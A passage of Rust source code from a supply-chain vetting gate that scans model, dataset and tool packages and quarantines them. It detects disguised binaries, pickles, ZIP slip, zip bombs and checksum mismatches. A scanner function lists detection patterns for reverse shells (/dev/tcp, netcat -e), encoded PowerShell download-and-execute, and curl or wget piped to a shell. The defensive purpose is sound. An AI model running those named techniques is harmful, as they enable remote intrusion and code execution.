            && slice.len() >= 4
            && &slice[0..4] == b"FEA1"
        {
            let mut f2 = open_nofollow(path)?;
            f2.seek(SeekFrom::Start(file_len - 4))?;
            let mut tail = [0u8; 4];
            f2.read_exact(&mut tail)?;
            if &tail == b"FEA1" {
                return Ok(("arrow".into(), true, None, vec![]));
            }
        }
        return Ok((
            "arrow".into(),
            false,
            Some("Arrow/IPC/Feather file missing valid ARROW1 header or IPC stream continuation marker".into()),
            vec![],
        ));
    }

    if name_lower.ends_with(".jsonl") || name_lower.ends_with(".ndjson") {
        const JSONL_SAMPLE_BYTES: usize = 256 * 1024;
        let f2 = open_nofollow(path)?;
        let mut buf = Vec::new();
        f2.take(JSONL_SAMPLE_BYTES as u64).read_to_end(&mut buf)?;
        if buf.contains(&0) {
            return Ok((
                "jsonl".into(),
                false,
                Some("JSONL/NDJSON file contains NUL bytes (possible binary smuggling)".into()),
                vec![],
            ));
        }
        let truncated = file_len > buf.len() as u64;
        let text = match decode_utf8_prefix(&buf, truncated) {
            Ok(s) => s,
            Err(e) => {
                return Ok((
                    "jsonl".into(),
                    false,
                    Some(format!("JSONL/NDJSON file is not valid UTF-8: {e}")),
                    vec![],
                ));
            }
        };
        let check_slice = if truncated {
            match text.rfind('\n') {
                Some(idx) => &text[..idx],
                None => {
                    let trimmed = text.trim_start();
                    if trimmed.is_empty()
                        || matches!(
                            trimmed.as_bytes()[0],
                            b'{' | b'[' | b'"' | b'-' | b'0'..=b'9' | b't' | b'f' | b'n'
                        )
                    {
                        return Ok(("jsonl".into(), true, None, vec![]));
                    }
                    return Ok((
                        "jsonl".into(),
                        false,
                        Some("JSONL/NDJSON line 1 does not start with valid JSON".into()),
                        vec![],
                    ));
                }
            }
        } else {
            text
        };
        let mut checked = 0usize;
        for (idx, raw_line) in check_slice.lines().enumerate() {
            let line = raw_line.trim();
            if line.is_empty() {
                continue;
            }
            if let Err(e) = serde_json::from_str::<serde_json::Value>(line) {
                return Ok((
                    "jsonl".into(),
                    false,
                    Some(format!("JSONL/NDJSON line {} is not valid JSON: {e}", idx + 1)),
                    vec![],
                ));
            }
            checked += 1;
            if checked >= 20 {
                break;
            }
        }
        return Ok(("jsonl".into(), true, None, vec![]));
    }

    if name_lower.ends_with(".csv") || name_lower.ends_with(".tsv") {
        const CSV_SAMPLE_BYTES: usize = 64 * 1024;
        let f2 = open_nofollow(path)?;
        let mut buf = Vec::new();
        f2.take(CSV_SAMPLE_BYTES as u64).read_to_end(&mut buf)?;
        if buf.contains(&0) {
            return Ok((
                "csv".into(),
                false,
                Some("CSV/TSV file contains NUL bytes (possible binary smuggling)".into()),
                vec![],
            ));
        }
        let truncated = file_len > buf.len() as u64;
        if let Err(e) = decode_utf8_prefix(&buf, truncated) {
            return Ok((
                "csv".into(),
                false,
                Some(format!("CSV/TSV file is not valid UTF-8: {e}")),
                vec![],
            ));
        }
        return Ok(("csv".into(), true, None, vec![]));
    }

    // 4. Archives & executables
    if slice.len() >= 4 && &slice[0..4] == b"\x7fELF" {
        return Ok(("elf".into(), true, None, vec![]));
    }
    if slice.len() >= 2 && &slice[0..2] == b"#!" {
        return Ok(("script".into(), true, None, vec![]));
    }
    if slice.len() >= 2 && slice[0] == 0x1f && slice[1] == 0x8b {
        return Ok(("gzip".into(), true, None, vec![]));
    }
    if slice.len() >= 4 && &slice[0..4] == b"PK\x03\x04" {
        return Ok(("zip".into(), true, None, vec![]));
    }

    Ok(("binary".into(), true, None, vec![]))
}

/// Decodes a UTF-8 byte buffer, trimming an incomplete trailing multi-byte UTF-8 sequence
/// when truncated is true (e.g. a 64 KB or 256 KB sample prefix of a larger file).
fn decode_utf8_prefix(buf: &[u8], truncated: bool) -> std::result::Result<&str, std::str::Utf8Error> {
    match std::str::from_utf8(buf) {
        Ok(s) => Ok(s),
        Err(e) if truncated && e.error_len().is_none() => std::str::from_utf8(&buf[..e.valid_up_to()]),
        Err(e) => Err(e),
    }
}

fn check_suspicious_file(rel: &Path, format: &str, asset_type: &str) -> Option<String> {
    // Tools legitimately contain executables, scripts, and archives.
    if asset_type.eq_ignore_ascii_case("tool") {
        return None;
    }
    let ext = rel
        .extension()
        .and_then(|s| s.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    if SUSPICIOUS_SCRIPT_EXTS.contains(&ext.as_str()) {
        return Some(format!(
            "unexpected executable or script file '.{ext}' inside {asset_type} weight pack"
        ));
    }
    if format == "elf" {
        return Some(format!(
            "unexpected ELF executable binary inside {asset_type} weight pack"
        ));
    }
    if format == "script" {
        return Some(format!(
            "unexpected shebang (#!) script inside {asset_type} weight pack"
        ));
    }
    None
}


/// Windows / native executable extensions (LeaderboardCoup hardening).
const NATIVE_BINARY_EXTS: &[&str] = &[
    "exe", "dll", "bat", "cmd", "ps1", "scr", "msi", "vbs", "com", "pif", "sys", "cpl", "hta",
];
const JS_PAYLOAD_EXTS: &[&str] = &["js", "mjs", "cjs"];
/// Extensions that are data, docs, or config and never executable source of a tool.
const DATA_OR_CONFIG_EXTS: &[&str] = &[
    "json", "jsonc", "json5", "jsonl", "md", "markdown", "txt", "rst", "yaml", "yml", "toml", "ini",
    "cfg", "csv", "tsv", "lock", "png", "jpg", "jpeg", "gif", "svg", "webp", "pdf",
];
const DATA_OR_CONFIG_NAMES: &[&str] = &["license", "licence", "notice", "readme", "changelog", ".gitignore", ".npmignore"];

fn ext_lower(rel: &Path) -> String {
    rel.extension().and_then(|s| s.to_str()).unwrap_or("").to_ascii_lowercase()
}

fn file_name_lower(rel: &Path) -> String {
    rel.file_name().and_then(|s| s.to_str()).unwrap_or("").to_ascii_lowercase()
}

/// Identifies a native executable by magic bytes, regardless of file extension:
/// ELF, PE (MZ + PE\0\0 signature), Mach-O (thin, 32/64, both endiannesses) and
/// Mach-O universal / Java class (0xCAFEBABE).
fn native_binary_magic(path: &Path) -> Result<Option<&'static str>> {
    use std::io::{Seek, SeekFrom};
    let mut f = open_nofollow(path)?;
    let mut head = [0u8; 64];
    let n = f.read(&mut head)?;
    let b = &head[..n];
    if b.len() >= 4 && &b[0..4] == b"\x7fELF" {
        return Ok(Some("ELF"));
    }
    const MACHO: &[[u8; 4]] = &[
        [0xfe, 0xed, 0xfa, 0xce],
        [0xfe, 0xed, 0xfa, 0xcf],
        [0xce, 0xfa, 0xed, 0xfe],
        [0xcf, 0xfa, 0xed, 0xfe],
        [0xca, 0xfe, 0xba, 0xbe],
        [0xbe, 0xba, 0xfe, 0xca],
    ];
    if b.len() >= 4 && MACHO.iter().any(|m| b[0..4] == m[..]) {
        return Ok(Some("Mach-O"));
    }
    if b.len() >= 2 && &b[0..2] == b"MZ" {
        let mut off = [0u8; 4];
        let mut sig_at: Option<u64> = None;
        if f.seek(SeekFrom::Start(0x3c)).is_ok() && f.read_exact(&mut off).is_ok() {
            sig_at = Some(u32::from_le_bytes(off) as u64);
        }
        if let Some(off) = sig_at
            && off >= 0x40
            && f.seek(SeekFrom::Start(off)).is_ok()
        {
            let mut sig = [0u8; 4];
            if f.read_exact(&mut sig).is_ok() && &sig == b"PE\0\0" {
                return Ok(Some("PE"));
            }
        }
    }
    Ok(None)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum PackageKind {
    /// Directory containing a SKILL.md skill definition.
    Skill,
    /// @tsconfig/* style or pure JSON/config package.
    ConfigOnly,
}

impl PackageKind {
    fn label(self) -> &'static str {
        match self {
            PackageKind::Skill => "skill package (SKILL.md)",
            PackageKind::ConfigOnly => "config-only package",
        }
    }
}

/// Detects config-only packages (e.g. @tsconfig/*) and SKILL.md skill packs,
/// which should never ship executable JavaScript payloads.
fn detect_config_or_skill_package(pairs: &[(PathBuf, PathBuf)]) -> Option<PackageKind> {
    if pairs.iter().any(|(_, rel)| file_name_lower(rel) == "skill.md") {
        return Some(PackageKind::Skill);
    }
    let mut saw_package_json = false;
    let mut tsconfig_named = false;
    let mut declares_code_entry = false;
    let mut other_config_json = false;
    let mut all_data_or_config = true;
    for (abs, rel) in pairs {
        let name = file_name_lower(rel);
        let ext = ext_lower(rel);
        if name == "package.json" {
            saw_package_json = true;
            if let Ok(mut f) = open_nofollow(abs) {
                let mut txt = String::new();
                let _ = f.by_ref().take(1024 * 1024).read_to_string(&mut txt);
                if let Ok(v) = serde_json::from_str::<serde_json::Value>(&txt)
                    && let Some(obj) = v.as_object()
                {
                    let pkg = obj.get("name").and_then(|n| n.as_str()).unwrap_or("").to_ascii_lowercase();
                    if pkg.starts_with("@tsconfig/") || pkg == "tsconfig" || pkg.starts_with("tsconfig-") {
                        tsconfig_named = true;
                    }
                    if ["bin", "main", "module", "exports", "browser", "scripts"]
                        .iter()
                        .any(|k| obj.get(*k).is_some_and(|v| !v.is_null()))
                    {
                        declares_code_entry = true;
                    }
                }
            }
        } else if ext == "json" || ext == "jsonc" {
            other_config_json = true;
        }
        let data_like = DATA_OR_CONFIG_EXTS.contains(&ext.as_str())
            || JS_PAYLOAD_EXTS.contains(&ext.as_str())
            || DATA_OR_CONFIG_NAMES.contains(&name.as_str());
        if !data_like {
            all_data_or_config = false;
        }
    }
    if tsconfig_named {
        return Some(PackageKind::ConfigOnly);
    }
    // Pure config JSON package: has package.json, declares no code entry point,
    // ships at least one other JSON config, and contains only data/config files.
    if saw_package_json && !declares_code_entry && other_config_json && all_data_or_config {
        return Some(PackageKind::ConfigOnly);
    }
    None
}

/// Check 4 payload hardening: unexpected JS in config-only / skill packages and
/// native binaries (by extension or by magic bytes) in non-binary packages.
fn check_payload_hardening(
    abs: &Path,
    rel: &Path,
    asset_type: &str,
    kind: Option<PackageKind>,
) -> Result<Option<String>> {
    let is_tool = asset_type.eq_ignore_ascii_case("tool");
    let ext = ext_lower(rel);

    if let Some(k) = kind
        && JS_PAYLOAD_EXTS.contains(&ext.as_str())
    {
        return Ok(Some(format!(
            "unexpected executable JavaScript '.{ext}' inside {}; config-only and skill packages must not ship JS payloads (LeaderboardCoup pattern)",
            k.label()
        )));
    }

    // Models/datasets are always non-binary packages; tools only when they are
    // config-only or skill packages (normal tool source repos may ship binaries,
    // EXCEPT native executables disguised under doc/image/text/config extensions).
    let non_binary_pkg = !is_tool || kind.is_some();
    if !non_binary_pkg {
        if DATA_OR_CONFIG_EXTS.contains(&ext.as_str())
            && let Some(magic) = native_binary_magic(abs)?
        {
            return Ok(Some(format!(
                "disguised {magic} native executable (magic bytes, named '.{ext}') inside tool package"
            )));
        }
        return Ok(None);
    }
    let pkg = kind.map(|k| k.label().to_string()).unwrap_or_else(|| format!("{asset_type} pack"));

    if NATIVE_BINARY_EXTS.contains(&ext.as_str()) {
        // Keep the pre-existing message for non-tool packs already covered by the script list.
        if !is_tool && SUSPICIOUS_SCRIPT_EXTS.contains(&ext.as_str()) {
            return Ok(None);
        }
        return Ok(Some(format!("suspicious Windows/native binary '.{ext}' inside {pkg}")));
    }
    if let Some(magic) = native_binary_magic(abs)? {
        if magic == "ELF" && !is_tool {
            // Already reported by check_suspicious_file for non-tool packs.
            return Ok(None);
        }
        return Ok(Some(format!(
            "disguised {magic} native executable (magic bytes{}) inside {pkg}",
            if ext.is_empty() { String::new() } else { format!(", named '.{ext}'") }
        )));
    }
    Ok(None)
}

const TOOL_SCRIPT_EXTS: &[&str] = &["sh", "bash", "zsh", "py", "ps1", "bat", "cmd"];
const TOOL_CHECKSUM_FILES: &[&str] = &["sha256sums", "checksums.txt", "sha256sums.txt"];

/// Scans a ZIP archive for zip-slip (../ or absolute paths), Unix symlink entries,
/// zip-bomb expansion ratios, and (for datasets) hidden scripts/executables/pickles.
fn scan_zip_archive(path: &Path, asset_type: &str) -> Result<Option<String>> {
    const ENTRY_BOMB_MIN_BYTES: u64 = 100 * 1024 * 1024;
    const ENTRY_BOMB_MAX_RATIO: u64 = 100;
    const TOTAL_BOMB_MIN_BYTES: u64 = 512 * 1024 * 1024;
    const TOTAL_BOMB_MAX_RATIO: u64 = 50;

    let is_dataset = asset_type.eq_ignore_ascii_case("dataset");
    let file = open_nofollow(path)?;
    let compressed_archive_len = file.metadata()?.len();
    let mut archive = match zip::ZipArchive::new(file) {
        Ok(a) => a,
        Err(e) => {
            if ext_lower(path) == "zip" {
                return Ok(Some(format!("corrupt or unreadable ZIP archive: {e}")));
            }
            return Ok(None);
        }
    };

    let mut total_uncompressed: u64 = 0;
    for i in 0..archive.len() {
        let entry = match archive.by_index(i) {
            Ok(e) => e,
            Err(e) => {
                return Ok(Some(format!("corrupt ZIP entry at index {i}: {e}")));
            }
        };
        let raw_name = entry.name().to_string();
        if !(entry.is_dir() && (raw_name == "./" || raw_name == ".")) {
            let trimmed = raw_name.trim_end_matches('/');
            if trimmed.is_empty() || raw_name.starts_with('/') || raw_name.contains('\\') {
                return Ok(Some(format!(
                    "unsafe ZIP entry path '{raw_name}': absolute or backslash path is forbidden"
                )));
            }
            if let Err(e) = validate_relative_path(Path::new(trimmed)) {
                return Ok(Some(format!("unsafe ZIP entry path '{raw_name}': {e}")));
            }
        }

        if entry.is_symlink()
            || entry.unix_mode().is_some_and(|mode| (mode >> 12) == 0o12)
        {
            return Ok(Some(format!(
                "forbidden symlink entry '{raw_name}' inside ZIP archive"
            )));
        }

        let uncomp = entry.size();
        let comp = entry.compressed_size();
        total_uncompressed = total_uncompressed.saturating_add(uncomp);
        if uncomp > ENTRY_BOMB_MIN_BYTES && (comp == 0 || uncomp / comp > ENTRY_BOMB_MAX_RATIO) {
            return Ok(Some(format!(
                "suspected ZIP bomb entry '{raw_name}' (uncompressed {uncomp} bytes vs compressed {comp} bytes)"
            )));
        }

        if is_dataset && !entry.is_dir() {
            let inner_ext = ext_lower(Path::new(&raw_name));
            if matches!(inner_ext.as_str(), "pkl" | "pickle") {
                return Ok(Some(format!(
                    "forbidden pickle entry '{raw_name}' inside dataset ZIP archive"
                )));
            }
            if SUSPICIOUS_SCRIPT_EXTS.contains(&inner_ext.as_str())
                || NATIVE_BINARY_EXTS.contains(&inner_ext.as_str())
            {
                return Ok(Some(format!(
                    "forbidden executable or script entry '{raw_name}' inside dataset ZIP archive"
                )));
            }
        }
    }

    if total_uncompressed > TOTAL_BOMB_MIN_BYTES
        && (compressed_archive_len == 0
            || total_uncompressed / compressed_archive_len > TOTAL_BOMB_MAX_RATIO)
    {
        return Ok(Some(format!(
            "suspected ZIP bomb archive (total uncompressed {total_uncompressed} bytes vs archive {compressed_archive_len} bytes)"
        )));
    }

    Ok(None)
}

fn pipe_targets_shell(after_pipe: &str) -> bool {
    let mut rest = after_pipe.trim_start();
    if let Some(stripped) = rest.strip_prefix("sudo")
        && stripped.starts_with(char::is_whitespace)
    {
        rest = stripped.trim_start();
    }
    let token = rest.split_whitespace().next().unwrap_or("");
    let base = token.rsplit('/').next().unwrap_or(token);
    matches!(
        base,
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "python" | "python3" | "eval"
    )
}

/// Scans a command or script text for high-signal drop-and-exec / reverse-shell patterns.
fn scan_critical_script_pattern(text: &str, is_ps1: bool) -> Option<&'static str> {
    for raw_line in text.lines() {
        let trimmed = raw_line.trim();
        if trimmed.is_empty()
            || (trimmed.starts_with('#') && !trimmed.starts_with("#!"))
            || trimmed.starts_with("//")
        {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if lower.starts_with("rem ") {
            continue;
        }

        if lower.contains("/dev/tcp/") {
            return Some("/dev/tcp/ reverse shell");
        }
        if lower.contains("nc -e ") || lower.contains("ncat -e ") || lower.contains("netcat -e ") {
            return Some("netcat -e reverse shell");
        }
        if (lower.contains("python ") || lower.contains("python3 "))
            && lower.contains("-c")
            && lower.contains("socket")
            && lower.contains("subprocess")
        {
            return Some("python socket+subprocess reverse shell");
        }
        if (lower.contains("powershell") || lower.contains("pwsh"))
            && (lower.contains(" -enc ")
                || lower.contains(" -encodedcommand")
                || lower.contains("iex(")
                || lower.contains("iex ")
                || lower.contains("invoke-expression"))
        {
            return Some("obfuscated PowerShell execution");
        }
        if is_ps1
            && (lower.contains("iex(") || lower.contains("invoke-expression"))
            && (lower.contains("downloadstring")
                || lower.contains("webclient")
                || lower.contains("frombase64string"))
        {
            return Some("PowerShell download-and-execute");
        }

        for (idx, _) in lower.match_indices('|') {
            if lower.as_bytes().get(idx + 1) == Some(&b'|')
                || (idx > 0 && lower.as_bytes().get(idx - 1) == Some(&b'|'))
            {
                continue;
            }
            let before = &lower[..idx];
            let after = &lower[idx + 1..];
            if !pipe_targets_shell(after) {
                continue;
            }
            if before.contains("curl ") || before.starts_with("curl\t") {
                return Some("curl piped to shell");
            }
            if before.contains("wget ") || before.starts_with("wget\t") {
                return Some("wget piped to shell");
            }
            if before.contains("base64")
                && (before.contains(" -d") || before.contains("--decode"))
            {
                return Some("base64-decoded payload piped to shell");
            }
        }
    }
    None
}

/// Scans tool package package.json lifecycle hooks and shell/Python/PowerShell scripts
/// for high-signal drop-and-exec patterns. Returns (critical_error, warnings).
fn scan_tool_scripts_and_hooks(
    abs: &Path,
    rel: &Path,
    format: &str,
) -> Result<(Option<String>, Vec<String>)> {
    const MAX_SCRIPT_SCAN_BYTES: u64 = 1024 * 1024;
    let name = file_name_lower(rel);
    let ext = ext_lower(rel);
    let mut warnings = Vec::new();

    if name == "package.json" {
        let f = open_nofollow(abs)?;
        let mut buf = Vec::new();
        f.take(MAX_SCRIPT_SCAN_BYTES).read_to_end(&mut buf)?;
        let text = String::from_utf8_lossy(&buf);
        if let Ok(v) = serde_json::from_str::<serde_json::Value>(&text)
            && let Some(scripts) = v.get("scripts").and_then(|s| s.as_object())
        {
            for hook in ["preinstall", "install", "postinstall", "prepare"] {
                if let Some(cmd) = scripts.get(hook).and_then(|c| c.as_str()) {
                    let trimmed = cmd.trim();
                    if trimmed.is_empty() {
                        continue;
                    }
                    if let Some(pat) = scan_critical_script_pattern(trimmed, false) {
                        return Ok((
                            Some(format!(
                                "critical drop-and-exec pattern ({pat}) in package.json '{hook}' hook"
                            )),
                            warnings,
                        ));
                    }
                    let preview: String = trimmed.chars().take(120).collect();
                    warnings.push(format!(
                        "package.json declares '{hook}' lifecycle hook: {preview}"
                    ));
                }
            }
        }
        return Ok((None, warnings));
    }

    let is_script = TOOL_SCRIPT_EXTS.contains(&ext.as_str())
        || matches!(name.as_str(), "makefile" | "setup.py")
        || format == "script";
    if is_script {
        let f = open_nofollow(abs)?;
        let mut buf = Vec::new();
        f.take(MAX_SCRIPT_SCAN_BYTES).read_to_end(&mut buf)?;
        let text = String::from_utf8_lossy(&buf);
        if let Some(pat) = scan_critical_script_pattern(&text, ext == "ps1") {
            return Ok((
                Some(format!(
                    "high-risk drop-and-exec/obfuscated script pattern detected ({pat})"
                )),
                warnings,
            ));
        }
    }

    Ok((None, warnings))
}

fn normalize_rel_key(p: &Path) -> String {
    p.to_string_lossy()
        .replace('\\', "/")
        .trim_start_matches("./")
        .to_string()
}

/// Parses a standard SHA256SUMS / checksums.txt file and verifies every listed file
/// that exists in computed_hashes. Returns a list of (listed_file, error_message) mismatches.
fn verify_bundled_checksum_file(
    abs: &Path,
    rel: &Path,
    computed_hashes: &HashMap<String, String>,
) -> Result<Vec<(String, String)>> {
    const MAX_SUMS_BYTES: u64 = 1024 * 1024;
    let f = open_nofollow(abs)?;
    let mut buf = Vec::new();
    f.take(MAX_SUMS_BYTES).read_to_end(&mut buf)?;
    let text = String::from_utf8_lossy(&buf);
    let parent = rel.parent();
    let mut mismatches = Vec::new();

    for raw_line in text.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let mut parts = line.splitn(2, char::is_whitespace);
        let Some(hash_str) = parts.next() else {
            continue;
        };
        let Some(rest) = parts.next() else {
            continue;
        };
        if hash_str.len() != 64 || !hash_str.bytes().all(|b| b.is_ascii_hexdigit()) {
            continue;
        }
        let listed = rest.trim_start().trim_start_matches('*').trim_start_matches("./");
        if listed.is_empty() {
            continue;
        }
        let candidate = match parent {
            Some(dir) if !dir.as_os_str().is_empty() => normalize_rel_key(&dir.join(listed)),
            _ => listed.replace('\\', "/"),
        };
        let actual_opt = computed_hashes
            .get(&candidate)
            .or_else(|| computed_hashes.get(listed));
        if let Some(actual) = actual_opt
            && !actual.eq_ignore_ascii_case(hash_str)
        {
            mismatches.push((
                candidate.clone(),
                format!(
                    "bundled checksum mismatch in '{}' for '{}': expected {}, got {}",
                    rel.display(),
                    candidate,
                    hash_str,
                    actual
                ),
            ));
        }
    }

    Ok(mismatches)
}

fn collect_files(root: &Path, base: &Path, out: &mut Vec<(PathBuf, PathBuf)>) -> Result<()> {
    let meta = std::fs::symlink_metadata(root)?;
    if meta.file_type().is_symlink() {
        return Err(OmogError::UnsafePath {
            path: root.to_path_buf(),
            reason: "symlinks are forbidden".into(),
        });
    }
    if meta.is_file() {
        let rel = if root == base {
            PathBuf::from(
                root.file_name()
                    .ok_or_else(|| OmogError::UnsafePath {
                        path: root.to_path_buf(),
                        reason: "file has no filename".into(),
                    })?,
            )
        } else {
            root.strip_prefix(base)
                .map_err(|_| OmogError::UnsafePath {
                    path: root.to_path_buf(),
                    reason: "failed to compute relative path".into(),
                })?
                .to_path_buf()
        };
        out.push((root.to_path_buf(), rel));
        return Ok(());
    }
    if meta.is_dir() {
        for entry in std::fs::read_dir(root)? {
            let entry = entry?;
            collect_files(&entry.path(), base, out)?;
        }
    }
    Ok(())
}

pub fn build_quarantine_report(
    transfer_id: &str,
    failing_file: &str,
    check_name: &str,
    severity: &str,
    reason: &str,
) -> QuarantineReport {
    QuarantineReport {
        transfer_id: transfer_id.to_string(),
        failing_file: failing_file.to_string(),
        check_name: check_name.to_string(),
        severity: severity.to_string(),
        reason: reason.to_string(),
        remediation_steps: vec![
            "Inspect the full vetting report and failing file before taking action.".into(),
            "Keep quarantined if you do not recognize the upstream publisher or file format.".into(),
            "Delete from quarantine to reclaim NVMe staging space (item will never be promoted or seeded while quarantined).".into(),
        ],
        quarantined_at: Utc::now().to_rfc3339(),
    }
}

/// Full 5-check malicious-code and integrity vetting gate.
pub fn verify_path_for_transfer(
    path: &Path,
    asset_type: &str,
    expected_sha256: Option<&HashMap<String, String>>,
    transfer_id: &str,
) -> Result<VerifyReport> {
    let mut pairs = Vec::new();
    if let Err(e) = collect_files(path, path, &mut pairs) {
        let reason = e.to_string();
        let file_str = path.to_string_lossy().to_string();
        let qr = build_quarantine_report(
            transfer_id,
            &file_str,
            "suspicious_file_script_scan",
            "critical",
            &reason,
        );
        return Ok(VerifyReport {
            passed: false,
            vetting_status: "quarantined".into(),
            checks: vec![VettingCheckResult {
                check_name: "suspicious_file_script_scan".into(),
                passed: false,
                severity: "critical".into(),
                failing_file: Some(file_str),
                reason: reason.clone(),
            }],
            quarantine_report: Some(qr),
            files: vec![],
            errors: vec![reason],
            warnings: vec![],
        });
    }

    let rels: Vec<PathBuf> = pairs.iter().map(|(_, r)| r.clone()).collect();
    if let Err(e) = check_case_collisions(&rels) {
        let reason = e.to_string();
        let qr = build_quarantine_report(
            transfer_id,
            &path.to_string_lossy(),
            "suspicious_file_script_scan",
            "critical",
            &reason,
        );
        return Ok(VerifyReport {
            passed: false,
            vetting_status: "quarantined".into(),
            checks: vec![VettingCheckResult {
                check_name: "suspicious_file_script_scan".into(),
                passed: false,
                severity: "critical".into(),
                failing_file: Some(path.to_string_lossy().to_string()),
                reason: reason.clone(),
            }],
            quarantine_report: Some(qr),
            files: vec![],
            errors: vec![reason],
            warnings: vec![],
        });
    }

    let mut files = Vec::new();
    let mut errors = Vec::new();
    let mut warnings = Vec::new();
    let mut first_failure: Option<(String, String, String, String)> = None;

    let mut sha_ok = true;
    let mut pickle_ok = true;
    let mut header_ok_all = true;
    let mut script_ok = true;
    let pkg_kind = detect_config_or_skill_package(&pairs);
    let is_dataset = asset_type.eq_ignore_ascii_case("dataset");
    let is_tool = asset_type.eq_ignore_ascii_case("tool");
    let mut computed_hashes: HashMap<String, String> = HashMap::new();
    let mut checksum_manifests: Vec<(PathBuf, PathBuf)> = Vec::new();

    for (abs, rel) in pairs {
        let rel_str = rel.to_string_lossy().to_string();
        let (sha256, size_bytes) = sha256_file(&abs)?;
        computed_hashes.insert(normalize_rel_key(&rel), sha256.clone());
        if is_tool && TOOL_CHECKSUM_FILES.contains(&file_name_lower(&rel).as_str()) {
            checksum_manifests.push((abs.clone(), rel.clone()));
        }

        // Check 1: SHA-256 verification
        if let Some(map) = expected_sha256
            && let Some(expected) = map.get(&rel_str)
            && !expected.eq_ignore_ascii_case(&sha256)
        {
            sha_ok = false;
            let msg = format!(
                "SHA-256 mismatch for '{rel_str}': expected {expected}, got {sha256}"
            );
            errors.push(msg.clone());
            if first_failure.is_none() {
                first_failure = Some((
                    rel_str.clone(),
                    "sha256_integrity".into(),
                    "critical".into(),
                    msg,
                ));
            }
        }

        // Check 2: Pickle & code-execution scan (raw pickle + zip-wrapped PyTorch checkpoints)
        let (has_pickle, pickle_danger) = scan_file_for_pickle(&abs)?;
        let mut f_warnings = Vec::new();
        if let Some(danger_msg) = pickle_danger {
            pickle_ok = false;
            errors.push(format!("{rel_str}: {danger_msg}"));
            if first_failure.is_none() {
                first_failure = Some((
                    rel_str.clone(),
                    "pickle_code_exec_scan".into(),
                    "critical".into(),
                    danger_msg,
                ));
            }
        } else if has_pickle && is_dataset {
            pickle_ok = false;
            let msg = "pickle payload (.pkl/.pickle) is forbidden in dataset bundles — use safe data formats (Parquet, Arrow, JSONL, CSV)".to_string();
            errors.push(format!("{rel_str}: {msg}"));
            if first_failure.is_none() {
                first_failure = Some((
                    rel_str.clone(),
                    "pickle_code_exec_scan".into(),
                    "critical".into(),
                    msg,
                ));
            }
        } else if has_pickle {
            f_warnings.push(
                "Pickle-serialized checkpoint present; prefer SafeTensors or GGUF when available"
                    .into(),
            );
        }

        // Check 3: GGUF / SafeTensors / dataset format header + payload bounds
        let (format, header_ok, header_err, hdr_warns) = inspect_header_and_bounds(&abs)?;
        f_warnings.extend(hdr_warns);

        // Check 4: Suspicious executables/scripts, ZIP archive safety, and tool install-hook/script red flags
        // Evaluated before recording header_err as first_failure so disguised native binaries
        // (e.g. Mach-O/ELF/PE named .csv or .parquet) surface as disguised executables first.
        let mut suspicious = match check_suspicious_file(&rel, &format, asset_type) {
            Some(e) => Some(e),
            None => check_payload_hardening(&abs, &rel, asset_type, pkg_kind)?,
        };
        if suspicious.is_none()
            && (is_dataset || is_tool)
            && (format == "zip" || ext_lower(&rel) == "zip")
        {
            suspicious = scan_zip_archive(&abs, asset_type)?;
        }
        if suspicious.is_none() && is_tool {
            let (tool_err, tool_warns) = scan_tool_scripts_and_hooks(&abs, &rel, &format)?;
            f_warnings.extend(tool_warns);
            suspicious = tool_err;
        }
        if let Some(script_err) = suspicious {
            script_ok = false;
            errors.push(format!("{rel_str}: {script_err}"));
            if first_failure.is_none() {
                first_failure = Some((
                    rel_str.clone(),
                    "suspicious_file_script_scan".into(),
                    "critical".into(),
                    script_err,
                ));
            }
        }
        if let Some(herr) = header_err {
            header_ok_all = false;
            errors.push(format!("{rel_str}: {herr}"));
            if first_failure.is_none() {
                first_failure = Some((
                    rel_str.clone(),
                    "header_payload_integrity".into(),
                    "critical".into(),
                    herr,
                ));
            }
        }

        warnings.extend(f_warnings.iter().cloned());
        files.push(FileVerifyResult {
            relative_path: rel_str,
            size_bytes,
            sha256,
            format,
            header_ok,
            has_pickle,
            warnings: f_warnings,
        });
    }

    // Tool bundled checksum manifest verification (SHA256SUMS / checksums.txt / sha256sums.txt)
    for (manifest_abs, manifest_rel) in checksum_manifests {
        for (target_rel, msg) in
            verify_bundled_checksum_file(&manifest_abs, &manifest_rel, &computed_hashes)?
        {
            sha_ok = false;
            errors.push(msg.clone());
            if first_failure.is_none() {
                first_failure = Some((
                    target_rel,
                    "sha256_integrity".into(),
                    "critical".into(),
                    msg,
                ));
            }
        }
    }

    let passed = errors.is_empty();
    let quarantine_report = first_failure.map(|(file, check, sev, reason)| {
        build_quarantine_report(transfer_id, &file, &check, &sev, &reason)
    });

    let checks = vec![
        VettingCheckResult {
            check_name: "sha256_integrity".into(),
            passed: sha_ok,
            severity: if sha_ok { "info" } else { "critical" }.into(),
            failing_file: None,
            reason: if sha_ok {
                "Per-file SHA-256 digests computed and verified".into()
            } else {
                "One or more files failed SHA-256 verification".into()
            },
        },
        VettingCheckResult {
            check_name: "pickle_code_exec_scan".into(),
            passed: pickle_ok,
            severity: if pickle_ok { "info" } else { "critical" }.into(),
            failing_file: None,
            reason: if pickle_ok {
                "No malicious pickle opcodes or code-execution payloads detected".into()
            } else {
                "Malicious pickle / code-execution payload detected".into()
            },
        },
        VettingCheckResult {
            check_name: "header_payload_integrity".into(),
            passed: header_ok_all,
            severity: if header_ok_all { "info" } else { "critical" }.into(),
            failing_file: None,
            reason: if header_ok_all {
                "GGUF/SafeTensors and dataset format headers verified".into()
            } else {
                "Malformed header or out-of-bounds tensor offsets detected".into()
            },
        },
        VettingCheckResult {
            check_name: "suspicious_file_script_scan".into(),
            passed: script_ok,
            severity: if script_ok { "info" } else { "critical" }.into(),
            failing_file: None,
            reason: if script_ok {
                "No symlinks, path traversal, NTFS hazards, or unexpected scripts detected".into()
            } else {
                "Unexpected executable/script or unsafe path detected".into()
            },
        },
        VettingCheckResult {
            check_name: "quarantine_gate".into(),
            passed,
            severity: if passed { "info" } else { "critical" }.into(),
            failing_file: quarantine_report.as_ref().map(|q| q.failing_file.clone()),
            reason: if passed {
                "All vetting checks passed — eligible for promotion".into()
            } else {
                "Quarantined automatically — promotion and seeding blocked".into()
            },
        },
    ];

    Ok(VerifyReport {
        passed,
        vetting_status: if passed { "vetted" } else { "quarantined" }.into(),
        checks,
        quarantine_report,
        files,
        errors,
        warnings,
    })
}

pub fn verify_path(
    path: &Path,
